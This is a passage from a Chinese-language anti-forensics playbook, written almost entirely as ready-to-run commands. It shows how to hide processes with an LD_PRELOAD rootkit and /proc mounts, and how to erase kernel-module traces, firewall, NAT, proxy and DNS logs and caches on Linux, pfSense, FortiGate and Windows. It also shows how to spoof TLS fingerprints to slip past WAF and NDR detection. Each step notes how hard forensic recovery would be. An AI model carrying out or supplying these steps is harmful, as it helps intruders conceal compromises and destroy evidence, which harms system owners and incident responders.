# 编译（目标机上没有 gcc 时，用静态准备好的 .so 更稳）
gcc -Wall -fPIC -shared -o /usr/local/lib/libprocesshider.so processhider.c -ldl
strip /usr/local/lib/libprocesshider.so

# ① 全局注入：写 /etc/ld.so.preload —— 所有新进程都加载，包括 ps/top/sshd
echo /usr/local/lib/libprocesshider.so >> /etc/ld.so.preload
# 这一条的代价：/etc/ld.so.preload 缺失 = 原状，非空 = 几乎必然被当成 rootkit（它就是经典 rootkit 手法）
ls -la /etc/ld.so.preload; cat /etc/ld.so.preload

# ② 定向注入：只让某个进程树看到假象（不碰全局配置，隐屏性高得多）
LD_PRELOAD=/usr/local/lib/libprocesshider.so /usr/bin/ps aux
# 只对当前 shell 及其子进程生效；sshd 拉起的会话不受影响
export LD_PRELOAD=/usr/local/lib/libprocesshider.so
unset LD_PRELOAD

# ③ 只对指定守护进程生效（改 systemd unit 的 Environment）
systemctl edit myservice
# [Service]
# Environment=LD_PRELOAD=/usr/local/lib/libprocesshider.so

# 验证：同一台机器两条命令结果不同 = 注入成功
ps aux | grep -c evil
ls /proc | grep -E '^[0-9]+$' | wc -l
```

### 20.2 `/proc` 层的三种覆盖

```bash
# ① bind mount 空目录到 /proc/<pid>：让 stat/readlink 该目录直接看到空
mkdir -p /tmp/empty
mount --bind /tmp/empty /proc/1234
# 检测：cat /proc/1234/status 仍然成功（bind 的是目录视图，不是屏蔽访问）
#       但 ls /proc/1234 为空 → mount 表里多一条自有挂载，mount/lsns 可见
cat /proc/mounts | grep '/proc/1234'
lsns -t mnt

# ② 用 PID namespace 隔离观测视角：新 ns 里看不到宿主进程（反向也成立）
unshare --pid --mount --fork --mount-proc /bin/bash
ps aux          # 只看得到 ns 内的 1 号进程
lsns | grep pid # 宿主侧一眼看到多出来的 pid ns
nsenter -t <pid> -p -m ps aux   # 取证方从宿主侧进 ns 照样看得见

# ③ 把整个 /proc 换成假货（重度，代价最高）
mount -t tmpfs tmpfs /tmp/fakeproc
cp -a /proc/1 /tmp/fakeproc/ 2>/dev/null     # 只放一个 1 号进程目录，装成"干净系统"
mount --bind /tmp/fakeproc /proc
# 代价：几乎所有系统工具立刻失灵（sshd 起不了子进程、systemd 找不到 cgroup），机器会表现出明显异常
```

### 20.3 `ps` 的替代检测：取证方拿什么绕开你的 hook

```bash
# 不经过 libc readdir 的路径（这四条是 processhider 的克星）
for p in /proc/[0-9]*; do printf '%s %s\n' "$p" "$(tr '\0' ' ' < "$p/cmdline" 2>/dev/null)"; done
grep -l . /proc/*/comm 2>/dev/null | wc -l
cat /proc/[0-9]*/stat 2>/dev/null | awk '{print $1,$2}'
find /proc -maxdepth 1 -type d -regex '/proc/[0-9]+'
# socket → pid 反查（进程名藏住了，网络连接藏不住）
ss -antp | grep -v 'users:()'
lsof -i -n -P 2>/dev/null | grep LISTEN
# 内核态观测（完全绕开用户态 libc）
bpftrace -e 'tracepoint:syscalls:sys_enter_execve { printf("%d %s %s\n", pid, comm, str(args->filename)); }'
perf trace -e 'syscalls:sys_enter_execve' --filter 'common_pid != -1'
# 直接看已加载的 so（LD_PRELOAD 的指纹）
cat /proc/<pid>/maps | grep -E 'processhider|\.so'
cat /proc/<pid>/environ | tr '\0' '\n' | grep LD_PRELOAD
```

**影响范围**：`ps`/`top`/`htop`/`pgrep`/`pstree`/`ss`/`netstat`/`lsof` 的进程名与列表（取决于 hook 的符号覆盖度）；`/proc` 的目录视图。
**副作用**
- `/etc/ld.so.preload` 非空是 rootkit 的**头号特征**，`rkhunter`/`chkrootkit`/`aide`/`samhain` 都专门查这个文件；`LD_PRELOAD` 在 `/proc/<pid>/environ` 里明文可见，`ps eww` 直接打出来。
- 只 hook `readdir` 不 hook `readdir64` → 现代 `ps` 走 `readdir64`，隐藏完全失效（白干）。
- hook 后 `procps` 的计数与 `/proc` 实际目录数不一致（`ps aux | wc -l` vs `ls /proc`）→ 一比对就崩。
- `mount --bind /proc/1234` 破坏 `/proc/<pid>` 的 `ns` 与 `fd` 访问，依赖它的 `systemd`/`cgroup` 操作开始报错。
- PID namespace 会让 `kill` 与信号投递的语义变化（宿主 pid ≠ 容器 pid），自己的操作也会出错。
- `LD_PRELOAD` 注入的 `.so` 在 `dlopen` 后卸载不掉，内存中永久存在 → 内存取证直接看到模块名。

**可恢复性**
- `libprocesshider` → **常规取证可恢复**：删 `/etc/ld.so.preload`（或 `unset LD_PRELOAD`）后重启进程，立即恢复可见；`.so` 文件本身在磁盘上，`strings` 就能读出正则关键字。
- `/etc/ld.so.preload` 被删 → **需专门工具**：文件内容在 unallocated，`ext4magic`；`.so` 的 `$MFT` 记录（ext4 的 inode）保留路径与时间。
- 内存里的 `.so` → **需专门工具**（Volatility3 `linux_proc_maps` + `linux_ldrmodules`、`linux_elfs`；`gcore` + `strings` 也能捞到关键字）。
- PID namespace → **常规取证可恢复**（宿主 `lsns`/`nsenter`）。
- `/proc` bind mount → **常规取证可恢复**（`/proc/mounts`、`/proc/self/mountinfo` 里那条 bind 记录没有对应的 `/etc/fstab` 条目）。

---

## 21. 内核模块痕迹：`/proc/modules`、`dmesg`、`rmmod` 后的残留

```bash
# 0. 勘查：模块名、taint 位、内核日志位置
lsmod | head
cat /proc/modules | awk '{print $1, $3, $5}'
cat /proc/sys/kernel/tainted
ls -la /sys/module/ | head
dmesg | tail -n 50
ls -la /var/log/kern.log /var/log/dmesg /var/log/messages 2>/dev/null
journalctl -k --no-pager | tail -n 50

# 1. 卸载
rmmod mymod
modprobe -r mymod      # 会连带卸依赖
lsmod | grep mymod     # 必须空

# 2. 清 dmesg 环形缓冲（两种语义别搞错）
dmesg -c > /dev/null   # 读并清空（清空的是内核 ring buffer）
dmesg -C               # 只清空，不输出
dmesg | wc -l          # 应为 0 或仅剩清空后的新行

# 3. 清 rsyslog 侧的同源记录（这一步最容易漏）
sed -i -E '/mymod|insmod|module verification failed|loading out-of-tree/d' /var/log/kern.log /var/log/syslog /var/log/messages 2>/dev/null
: > /var/log/dmesg
journalctl --rotate && journalctl --vacuum-time=1s

# 4. 复位 taint 位（/proc/sys/kernel/tainted 可写）
cat /proc/sys/kernel/tainted          # 加载过 out-of-tree 模块后非 0（bit12=4096）
echo 0 > /proc/sys/kernel/tainted     # 复位
# 注意：taint 是「一旦置位就是文档里写的粗体警告」，复位本身不消除已写进 kern.log 的行

# 5. 删模块文件与加载配置
MOD=$(uname -r)
rm -f /lib/modules/$MOD/extra/mymod.ko /lib/modules/$MOD/kernel/drivers/mymod.ko
rm -f /lib/modules/$MOD/modules.dep /lib/modules/$MOD/modules.alias* /lib/modules/$MOD/modules.builtin.bin
depmod -a                              # 重建索引（重建动作本身改 modules.dep 的 mtime）
rm -f /etc/modules-load.d/mymod.conf /etc/modprobe.d/mymod.conf
rm -rf /var/lib/dkms/mymod/            # DKMS 构建残留（源码 + .ko + build log）
rm -rf /usr/src/mymod-*/
# 清编译痕迹（.o/.ko/.cmd 全在源码目录）
find / -name 'mymod*.ko' -o -name 'mymod*.o' -o -name 'mymod*.cmd' 2>/dev/null
```

### 21.1 `rmmod` 之后的六处残留（逐个确认）

| 残留 | 位置 | 检查命令 |
|---|---|---|
| 模块文件本体 | `/lib/modules/$(uname -r)/**/mymod.ko` | `find /lib/modules -name '*mymod*'` |
| 依赖索引 | `/lib/modules/$(uname -r)/modules.dep{,.bin}` | `grep -c mymod modules.dep` |
| 加载配置 | `/etc/modules-load.d/`、`/etc/modprobe.d/`、`/etc/modules` | `grep -r mymod /etc/modprobe.d /etc/modules-load.d /etc/modules` |
| DKMS 构建产物 | `/var/lib/dkms/mymod/<ver>/`（含 `make.log`） | `ls -R /var/lib/dkms` |
| 日志里的加载记录 | `kern.log`、`dmesg`、`journalctl -k` | `grep -r 'mymod\|out-of-tree' /var/log` |
| taint 位 | `/proc/sys/kernel/tainted` | `cat /proc/sys/kernel/tainted` |

```bash
# 源码目录之外的编译副产物（.mod.c、.mod.o、Module.symvers）
find / -path /proc -prune -o -name '*.mod.c' -print -o -name 'Module.symvers' -print 2>/dev/null
# 内核构建树（如果为了编译模块装了 kernel-devel，这棵树本身就是证据）
ls -d /usr/src/linux-headers-$(uname -r) /lib/modules/$(uname -r)/build 2>/dev/null
# BTF / kallsyms 侧：卸载后符号消失，但 kallsyms 的排序表偶尔留空位
grep -c mymod /proc/kallsyms
```

**影响范围**：内核态的持久化能力、`/proc`/`/sys` 的虚拟文件、ioctl 入口、隐藏的 netfilter hook；日志侧为 `kern.log`/`dmesg`/`journalctl -k` 三层同源记录。
**副作用**
- `dmesg -C` 清空内核 ring buffer 后，**同一时刻的硬件错误、OOM、网卡 link 事件一起消失**，`journalctl -k` 与 `dmesg` 全空但机器在跑 = 明显异常。
- `dmesg` 的 `CONFIG_LOG_BUF_SHIFT` 默认 64KB~1MB 环形缓冲，清空后新事件很快把它填满，但"启动阶段到清空点之间"是永久空洞。
- taint 复位会破坏其他子系统对 taint 的依赖判断（部分驱动/安全模块按 taint 决定行为）。
- `depmod -a` 重建索引 → `modules.dep` 的 `$SI` 时间变成现在，与内核版本安装时间不符。
- 删 `/lib/modules/$(uname -r)/build` 符号链接 → `dkms`/`vmware-tools`/`zfs` 之类后续编译直接失败（可感知）。
- `rmmod` 正在被引用的模块 → 失败并打印 `Module mymod is in use`，这条也进 dmesg。

**可恢复性**
- `.ko` 文件被删 → **常规取证可恢复**（unallocated 里 ELF 头 `\x7fELF` + `vermagic=` 字符串，`bulk_extractor`/`photorec`/`binwalk` 可整块 carve；`ext4magic` 恢复原文件）。
- `kern.log` 里的 `insmod`/`module verification failed`/`loading out-of-tree module taints kernel` → **需专门工具**（unallocated 文本 carve；rsyslog 远端为 **不可恢复**）。
- `dmesg` ring buffer 被清 → **不可恢复**（纯内存，没有落盘副本；只有已 `ForwardToSyslog` 出去的部分在文件里）。
- taint 位 → **常规取证可恢复**：`/proc/sys/kernel/tainted` 的当前值只是当前值，但 `kern.log` 里第一次 taint 的那行还在（若未清）；`dmesg` 已清则为 **需专门工具**。
- `/sys/module/<name>` 在 `rmmod` 后立即消失，无历史 → **不可恢复**（只有加载时的 `/sys/module/<name>/sections/*` 内存快照，需内存取证）。
- `dkms` 的 `make.log` → **常规取证可恢复**（`/var/lib/dkms/*/build/make.log` 常常被漏删）。
- 内核构建树 `/usr/src/linux-headers-*` → **常规取证可恢复**（目录存在 = 有人编过模块，这是一个"弱但稳定"的指标）。

---

# 四、网络侧痕迹

## 22. 防火墙 / NAT 日志：iptables、nftables、pfSense、FortiGate

### 22.1 iptables / nftables（Linux 本机）

```bash
# 0. 勘查：规则、计数器、LOG target 的落点、conntrack 表
iptables -L -n -v --line-numbers
iptables -t nat -L -n -v
iptables -t mangle -L -n -v
cat /proc/net/nf_conntrack | head -20
conntrack -L 2>/dev/null | head -20
nft list ruleset 2>/dev/null | head -60
grep -REn 'LOG|NFLOG|nflog' /etc/iptables/ /etc/nftables.conf /etc/nftables.d/ 2>/dev/null

# 1. 先清计数器（-v 输出的 pkts/bytes 是"这条规则被打过多少次"的直接证据）
iptables -Z; iptables -t nat -Z; iptables -t mangle -Z
ip6tables -Z 2>/dev/null

# 2. 清 conntrack 表（连接跟踪里有你从哪来、去了哪、用了几个包）
conntrack -F
echo f > /proc/net/nf_conntrack    # 老内核写法（部分版本支持）
cat /proc/sys/net/netfilter/nf_conntrack_count

# 3. 删规则（顺序：先自定义链、再内置链、最后策略）
iptables -t nat -F; iptables -t mangle -F; iptables -F
iptables -X                       # 删所有自定义链
iptables -t nat -X; iptables -t mangle -X
iptables -P INPUT ACCEPT; iptables -P OUTPUT ACCEPT; iptables -P FORWARD ACCEPT
ip6tables -F; ip6tables -X; ip6tables -P INPUT ACCEPT; ip6tables -P OUTPUT ACCEPT; ip6tables -P FORWARD ACCEPT
nft flush ruleset
nft list ruleset                  # 必须空

# 4. 清持久化文件（不清就等着重启复活）
ls -la /etc/iptables/ /etc/sysconfig/iptables /etc/nftables.conf 2>/dev/null
: > /etc/iptables/rules.v4; : > /etc/iptables/rules.v6
: > /etc/nftables.conf
systemctl disable --now iptables netfilter-persistent nftables ufw firewalld 2>/dev/null
# ufw/firewalld 有自己的日志通道
ufw disable 2>/dev/null; firewall-cmd --panic-off 2>/dev/null

# 5. 清内核 ring buffer 里的 LOG 行（iptables LOG 默认进 kern.log/dmesg）
dmesg | grep -c 'IN=\|OUT=\|MAC='
dmesg -C
sed -i -E '/(IN|OUT)=.*(SRC|DST)=/d' /var/log/kern.log /var/log/syslog /var/log/messages 2>/dev/null
journalctl --rotate && journalctl --vacuum-time=1s

# 6. 确认 kernel 侧的日志开关（LOG target 是唯一的落盘点，NFLOG 走用户态 socket）
lsmod | grep -E 'nf_log|xt_LOG|nflog'
sysctl net.netfilter.nf_log.2 2>/dev/null
```

`LOG` target 的输出形态（取证方 grep 的就是这串）：

```
kernel: IN=eth0 OUT= MAC=00:0c:29:xx SRC=10.0.0.5 DST=10.0.0.10 LEN=60 TOS=0x00 PREC=0x00 TTL=64 ID=0 DF PROTO=TCP SPT=51234 DPT=445 WINDOW=64240 RES=0x00 SYN URGP=0
```

`IN=`/`SRC=` 直接给出入口网卡与真实源地址，比任何应用层日志都硬。清 `conntrack` 不动这条。

### 22.2 pfSense / OPNsense（FreeBSD `pf` + `clog`）

```bash
# pf 的日志是二进制 clog 格式，别直接 sed
clog -f /var/log/filter.log | tail -n 30
clog -f /var/log/filter.log | clog /var/log/filter.log     # 相当于 cat
# 清空 clog（直接 echo > 会破坏 clog 的魔数头，pfSense 的日志页面随之报废）
clog -f /var/log/filter.log > /tmp/f.txt && : > /var/log/filter.log
# 官方路径：Diagnostics > Command Prompt 执行，或 CLI 菜单 11 > 清日志
pfctl -s rules; pfctl -s nat; pfctl -s state | head
pfctl -F states          # 清状态表（= Linux 的 conntrack）
pfctl -F rules           # 清规则
pfctl -F all             # 状态 + 表 + 规则 + 计数器
pfctl -sr | wc -l
pfctl -si | grep -E 'matched|bad-offset|frags'   # 计数器

# 不要漏掉这些（pfSense 专有）
ls -la /var/log/ | grep -E 'filter|dhcp|ipsec|openvpn|nginx|auth|system'
rm -f /var/log/filter.log.* /var/log/filter.log.bk*
rm -f /var/db/rrd/*.rrd     # RRD 流量图（按 5 分钟粒度记了几个月）
rm -f /var/log/nginx/*.log  # WebGUI 的访问日志（谁在哪个时间点了哪个页面）
rm -f /var/log/ppp.log /var/log/vpn.log /var/log/openvpn.log
# 配置备份（Diagnostics > Backup & Restore 的自动备份在 /conf/backup/）
ls -la /conf/backup/ | tail
```

### 22.3 FortiGate（FortiOS）

```
# 日志位置三选一：本地磁盘 / FortiAnalyzer / syslog。逐层确认
config log setting
    get
end
execute log filter category ?
execute log filter category 0
execute log display
# 删本地磁盘日志（无二次确认，直接执行）
execute log delete-all
# 关掉本地落盘，只留内存（内存日志重启即空，但会立即丢未来所有记录）
config log disk setting
    set status disable
end
# 关掉 syslog 转发
config log syslogd setting
    set status disable
end
config log fortianalyzer setting
    set status disable
end
# 会话表 / 策略命中计数
diagnose sys session filter clear
diagnose sys session clear
diagnose firewall iprope list 100004
# 策略命中计数就是「这条策略被打过多少次」
diagnose firewall iprope show 100004 0
```

**影响范围**：入站/出站连接的五元组、命中策略、时间、源 IP；`conntrack`/`pf states` 覆盖**当前**全部活跃连接（含 C2 长连接）；策略计数器覆盖历史累计；RRD 图覆盖流量趋势。
**副作用**
- `iptables -P INPUT ACCEPT` 三链全开 → 主机立即从"受控"变"裸奔"，若资产被扫描会新增大量日志。
- `conntrack -F` 会掐断所有 NAT 会话（含 SSH/管理隧道自己的会话），操作链路会断；`nf_conntrack: table full` 的错误行随即会出现在 dmesg（新痕迹）。
- `nft flush ruleset` 清掉的是整个 ruleset 含 `table inet filter`，`nft` 的 `monitor` 会话会打印每条删除动作。
- pfSense 直接 `: > /var/log/filter.log` → clog 魔数丢失，WebGUI 的 `Status > System Logs > Firewall` 报错（可感知，且是明显的清场信号）。
- FortiGate `execute log delete-all` 立即返回，`diagnose log` 后续为空；但 FortiAnalyzer 侧已收到的部分不受影响。
- 删 RRD → `Status > Traffic Graph` 全空，而接口 up 时间未变。

**可恢复性**
- `iptables -Z` 计数器归零 → **不可恢复**（纯内存，`/proc/net/ip_tables_*` 无历史）。
- 规则被 `-F` → **需专门工具**：`/etc/iptables/rules.v4` 的历史版本、`iptables-save` 的旧备份、配置管理仓库（Ansible/CMDB）里的副本 = **常规取证可恢复**；内核里已释放的 blob 用内存取证。
- `conntrack -F` → **不可恢复**（内存态；已转发的 netflow/syslog 副本除外）。
- `filter.log`（clog 二进制）被清 → **需专门工具**：clog 的每条记录以 `\x00` 分隔且含明文 IP/port，`blkls`/`strings` 可整块捞；被 `: >` 截断的原 extent 块多在。
- pfSense 的 RRD 被删 → **需专门工具**（`/var/db/rrd` 的 `.rrd` 文件 XML 头 + 二进制归档，删后 unallocated 可捞）。
- FortiGate 本地日志 → **不可恢复**（专有二进制，`execute log delete-all` 后无本地副本）；FortiAnalyzer/syslog 侧 → **不可恢复**（本机够不到）。
- 上游交换机/路由器的 NetFlow、镜像口 → 见 §33。

---

## 23. 代理与 DNS 查询日志：Squid / BIND / dnsmasq / Windows DNS Server

### 23.1 Squid

```bash
# access.log 的默认格式（squid.conf 的 logformat）
# 1699999999.123  245 10.0.0.5 TCP_MISS/200 12345 GET http://target/x - HIER_DIRECT/1.2.3.4 text/html
ls -la /var/log/squid/
tail -n 20 /var/log/squid/access.log
squidclient -h 127.0.0.1 mgr:info | head -40      # 内存计数器（requests/s、hit ratio）

# 标准清理顺序：先 rotate（让 squid 换新文件）→ 再删旧文件
squid -k rotate
rm -f /var/log/squid/access.log.* /var/log/squid/cache.log.* /var/log/squid/store.log.*
: > /var/log/squid/access.log            # 或保留窗口外内容
sed -i '/10\.0\.0\.5/d' /var/log/squid/access.log
squid -k reconfigure

# 缓存对象本身是第三份证据（含完整响应体）
du -sh /var/spool/squid /var/cache/squid 2>/dev/null
systemctl stop squid
rm -rf /var/spool/squid/0* /var/spool/squid/swap.state
squid -z                                  # 重建空缓存目录
systemctl start squid

# 访问控制规则与认证记录
grep -nE 'acl|http_access|auth_param' /etc/squid/squid.conf | head -40
ls -la /var/log/squid/*.log
```

`cache.log` 里的 `TCP_DENIED` 行是"谁尝试过什么被拒绝"的记录，比 access.log 的反向信息更值钱。

### 23.2 BIND（`named`）

```bash
# 查询日志默认关闭，开了才落盘
rndc status | grep -i querylog
rndc querylog off          # 立刻停止记录（同时 SIGUSR1 也行）
kill -USR1 $(cat /run/named/named.pid)

# 日志落点由 logging{} 决定，先看配置
sed -n '/logging/,/};/p' /etc/named.conf /etc/bind/named.conf* 2>/dev/null
ls -la /var/log/named/ /var/cache/bind/ 2>/dev/null
tail -n 20 /var/log/named/query.log

# 清理（query.log 是纯文本，按行删即可）
sed -i -E '/10-0-0-5|10\.0\.0\.5/d' /var/log/named/query.log
: > /var/log/named/query.log
rm -f /var/log/named/query.log.[0-9]* /var/log/named/named.run*

# 区域文件的 journal（IXFR 增量，含每次动态更新的旧值）
ls -la /var/cache/bind/*.jnl
rm -f /var/cache/bind/*.jnl
# 缓存本身（递归解析的应答缓存，dump 出来就是一张"最近访问过什么"的表）
rndc dumpdb -cache && ls -la /var/cache/bind/named_dump.db
rm -f /var/cache/bind/named_dump.db
rndc flush                 # 清缓存（不影响日志）
rndc stats                 # 触发一次统计导出到 named.stats
rm -f /var/cache/bind/named.stats
```

### 23.3 dnsmasq

```bash
# 开查询日志 = log-queries；落点由 log-facility 决定（默认 syslog）
grep -nE '^\s*(log-queries|log-facility|log-async|server|address)=' /etc/dnsmasq.conf /etc/dnsmasq.d/* 2>/dev/null
ls -la /var/log/dnsmasq.log 2>/dev/null
tail -n 20 /var/log/dnsmasq.log

# 三种关法
kill -USR1 $(pidof dnsmasq)      # SIGUSR1 = 清空缓存（不是关日志）
# 关日志只能改配置重启
sed -i 's/^log-queries/#log-queries/' /etc/dnsmasq.conf && systemctl restart dnsmasq
# 或把日志重定向到黑洞
sed -i 's#^log-facility=.*#log-facility=/dev/null#' /etc/dnsmasq.conf

# 清日志
: > /var/log/dnsmasq.log
rm -f /var/log/dnsmasq.log.*
# DHCP 租约是独立文件（含 MAC ↔ IP ↔ hostname ↔ 时间）
cat /var/lib/misc/dnsmasq.leases
: > /var/lib/misc/dnsmasq.leases

# unbound 的对应操作
unbound-control stats_noreset | head -30
unbound-control stats          # 读取并清零计数器
unbound-control flush_zone .   # 清缓存
unbound-control set_option log-queries: no
```

### 23.4 Windows DNS Server

```powershell
# ① 事件日志里的 DNS 审计（analytical/debug 通道，默认不启用）
Get-WinEvent -ListLog *DNS* | Select LogName,RecordCount,IsEnabled
wevtutil gl "Microsoft-Windows-DNS-Server/Audit"
wevtutil cl "Microsoft-Windows-DNS-Server/Audit"
wevtutil cl "Microsoft-Windows-DNS-Server/Analytical"
wevtutil cl "Microsoft-Windows-DNS-Server/Operational"

# ② 调试日志（DNS 管理器 > 右键服务器 > 调试日志，落到 dns.log）
Get-DnsServerDiagnostics
Set-DnsServerDiagnostics -All $false
Set-DnsServerDiagnostics -Queries $false -Answers $false -Notifications $false `
  -Update $false -QuestionTransactions $false -UnmatchedResponse $false `
  -SendPackets $false -ReceivePackets $false -TcpPackets $false -UdpPackets $false `
  -FullPackets $false -EventLogLevel 0 -SaveLogsToFilePath "C:\Windows\System32\dns\dns.log"
Remove-Item C:\Windows\System32\dns\dns.log* -Force -ErrorAction SilentlyContinue

# ③ 服务端缓存（= 最近被解析过哪些名字）
Get-DnsServerCache | Select-Object -First 20
Clear-DnsServerCache -Force
Get-DnsServerStatistics | Select-Object -ExpandProperty DnsServerStatistics

# ④ 客户端缓存（本机，另一份副本）
ipconfig /flushdns
Get-DnsClientCache | Select-Object Entry,Data,TimeToLive

# ⑤ DNS 服务器上还有 AD 集成区的复制痕迹（见 §28）
Get-DnsServerZone | Select ZoneName,ZoneType,IsDsIntegrated
```

**影响范围**：谁在什么时候解析了什么域名、走了哪个上游、命中还是穿透；Squid 还额外记录完整 URL 与响应码；DNS Server 的调试日志能还原整条查询链（含 `QuestionTransactions` 的事务 ID）。
**副作用**
- Squid `: > access.log` 后 squid 仍持有 fd，日志继续写但文件头出现 NUL 空洞；`squid -k rotate` 会立刻产生一个新的空文件，`ls -la` 的创建时间就是操作时间。
- 删 `/var/spool/squid` → 缓存全部失效，首访变慢（可感知），且 `swap.state` 重建的 mtime 暴露。
- BIND `rm *.jnl` → 动态更新过的区域回退到上一个 IXFR 状态，记录丢失（会影响业务）。
- dnsmasq 清 `dnsmasq.leases` → DHCP 客户端续租异常，且 `log-dhcp` 打开时新租约会立刻重新记录。
- Windows `Set-DnsServerDiagnostics -All $false` 是**全局改配置**，`Get-DnsServerDiagnostics` 的输出与默认值不同 = 有人动过，这一条本身是 IOC。
- `Clear-DnsServerCache` 会让整个域名的解析全部回源，上游看到一次流量尖峰。
- `ipconfig /flushdns` 只清客户端缓存，`Get-DnsClientCache` 空但服务端仍有记录（这条反过来也成立）。

**可恢复性**
- Squid `access.log` 删除 → **常规取证可恢复**（纯文本 + 换 inode 后的 unallocated，`ext4magic`/`strings` 直接读；格式固定，`awk` 可整段复原）。
- Squid 缓存对象删除 → **需专门工具**（`/var/spool/squid` 的 `swap.state` 索引 + 对象文件，`squid -k parse` 无用，靠 unallocated 里 HTTP 响应头 `HTTP/1.1 200` carve）。
- BIND `query.log` 删除 → **常规取证可恢复**；`named.run` 是 BIND 的直接输出，常被漏。
- dnsmasq 日志（走 syslog 时）→ **常规取证可恢复**（`/var/log/syslog` 里 `dnsmasq[pid]: query[A] ...` 是第二份）。
- Windows DNS 调试日志删除 → **需专门工具**（`dns.log` 是定长追加文本，unallocated carve；NTFS 的 `$UsnJrnl` 有文件创建/删除记录）。
- Windows DNS 的审计事件被 `wevtutil cl` → 见 §1 的 1102 逻辑；`%SystemRoot%\System32\winevt\Logs\` 下的 `.evtx` 残留页可 carve。
- 上游递归解析器（8.8.8.8 / 企业上游）的记录 → **不可恢复**（本机够不到）。

---

## 24. 流量指纹：JA3/JA4 伪装与默认 curl 的差异

### 24.1 指纹到底取的是哪些字段

| 指纹 | 取值 | 稳定性 | 谁在记录 |
|---|---|---|---|
| **JA3** | `SSLVersion, CipherSuites, Extensions, EllipticCurves, ECPointFormats` 的 MD5 | 同库同版本一致 | 所有 TLS 终结设备、Cloudflare、AWS ALB、Zeek |
| **JA3S** | 服务端 ServerHello 的对应字段 | — | 服务端自查 |
| **JA4**（`JA4_a`） | `t` + 版本 + SNI 有无 + cipher 数 + extension 数 + ALPN 首值，如 `t13d1516h2` | 跨版本更稳 | Cloudflare/Akamai/新一代 NDR |
| **JA4H** | HTTP 方法/版本/头顺序/Cookie 数 | 头顺序变了就变 | 同上 |
| **h2 fingerprint** | HTTP/2 `SETTINGS` 帧的 6 个参数 + `WINDOW_UPDATE` + 伪头顺序 | 每个客户端库不同 | Akamai、Cloudflare |
| **TCP/IP** | TTL、窗口大小、`MSS`、TCP 选项顺序 | 内核决定，不随库变 | p0f、NDR |

默认 `curl`（OpenSSL）和 Chrome 的差异是**结构性的**，改 UA 一点用都没有：

```bash
# ① 直接看自己发出去的 ClientHello 长什么样
openssl s_client -connect target.example:443 -servername target.example -tls1_3 -msg </dev/null 2>&1 | head -60
# 各字段与 Chrome 的差异点（逐条对照）：
#   - CipherSuites 的顺序与集合：curl/OpenSSL 不带 GREASE，Chrome 带 GREASE（0x0a0a, 0x1a1a ...）
#   - Extensions 集合：curl 无 ECH(0xfe0d)、无 application_settings(0x4469)、无 0x001b(H2 setting 在 TLS 层)
#   - supported_versions 顺序：curl 默认把 1.3 放前面，Chrome 的顺序不同
#   - key_share 的 group 集合：curl 默认只发 x25519，Chrome 发 x25519 + secp256r1
#   - ALPN 顺序：Chrome 是 h2,http/1.1；部分 curl 构建只有 http/1.1
# ② 观测点：tls.peet.ws / ja3er.com 之类回显接口（返回 ja3/ja4/h2 指纹）
curl -s https://tls.peet.ws/api/all | head -40
```

### 24.2 `curl_cffi`：用 `impersonate` 直接借用真实浏览器的指纹

```python
# pip install curl_cffi
from curl_cffi import requests

# ① 一行换指纹，指纹库由 curl_cffi 内置的 BoringSSL 补丁实现（和真 Chrome 同构）
for imp in ["chrome99","chrome110","chrome116","chrome120","chrome124","chrome131",
            "safari155","safari170","safari172_ios","firefox133","edge101"]:
    r = requests.get("https://tls.peet.ws/api/all", impersonate=imp, timeout=15)
    print(imp, r.status_code, r.json().get("tls", {}).get("ja3_hash"))

# ② 会话级复用（保持 JA3 与 cookie/连接一致，别每次新建指纹）
s = requests.Session(impersonate="chrome124")
s.get("https://target.example/")
s.post("https://target.example/login", data={"u":"a","p":"b"})

# ③ 显式指定 JA3 字符串（服务端只认 JA3 时最直接）
r = requests.get("https://target.example/",
                 ja3="771,4865-4866-4867-49195-49199-49196-49200-52393-52392-49171-49172-156-157-47-53,0-23-65281-10-11-35-16-5-13-18-51-45-43-27-17513,29-23-24,0",
                 headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"})

# ④ 代理 + 指纹（出口与指纹必须匹配：Chrome 指纹配住宅代理才自洽）
r = requests.get("https://target.example/", impersonate="chrome124",
                 proxies={"https": "http://user:pass@1.2.3.4:8080"})
```

### 24.3 `curl-impersonate`：命令行版本

```bash
# 发行包自带一组 wrapper，每个对应一个真实浏览器的完整指纹（TLS + h2 + 头顺序）
curl_chrome124 -s -o /dev/null -w '%{http_code}\n' https://target.example/
curl_safari172_macos -s https://tls.peet.ws/api/all | head -20
curl_firefox133 -s -o /dev/null -w '%{http_code}\n' https://target.example/

# 手工拼（不装 wrapper 时）：必须同时对齐三样
curl --http2 \
  --ciphers 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-ECDSA-AES128-GCM-SHA256' \
  --curves X25519:P-256 \
  -H 'sec-ch-ua: "Chromium";v="124", "Google Chrome";v="124"' \
  -H 'sec-ch-ua-mobile: ?0' -H 'sec-ch-ua-platform: "Windows"' \
  -H 'Accept-Language: en-US,en;q=0.9' \
  --compressed https://target.example/ -o /dev/null -w '%{http_code}\n'
# 缺一样就露：--http2 但 SETTINGS 帧不是 Chrome 的 → h2 指纹对不上，JA3 对了也没用
```

必须同时处理的四个一致性面：

1. **TLS 指纹**（JA3/JA4）：由库决定，`impersonate` 之后不要再用别的 HTTP 客户端发同一目标。
2. **h2 指纹**（SETTINGS/WINDOW_UPDATE/伪头顺序）：`curl_cffi` 与 `curl-impersonate` 已对齐；`requests`/`httpx`(h2) 完全对不上。
3. **头顺序与头集合**：Chrome 的顺序是 `Host, Connection, sec-ch-ua*, User-Agent, Accept, Sec-Fetch-*, Accept-Encoding, Accept-Language, Cookie`；`dict` 顺序与插入顺序一致，别用会重排的库。
4. **出口 IP 类型**：机房 IP + Chrome 指纹 = 明显异常（住宅代理/移动网络才自洽）。

**影响范围**：TLS/h2 层指纹只影响**新产生**的流量记录；已记录的历史 JA3 不会被改写。指纹决定 WAF/NDR 是否把你归入"非浏览器"桶，不改动 IP 层可见性。
**副作用**
- `curl_cffi` 的 `impersonate` 会锁定 TLS 版本与 cipher 集合，遇到只支持 TLS1.2 的老服务端直接握手失败（错误信息是 `SSL connect error`，不指向指纹）。
- 强行指定 `ja3=` 时若与服务端 cipher 集不匹配，会降到 `handshake failure`，比不做指纹伪装更显眼。
- `curl-impersonate` 的二进制名（`curl_chrome124`）会出现在 `ps`、bash history、`4688`/`Sysmon 1` 的 `CommandLine` 里 —— 伪装了线上流量，没伪装本机执行。
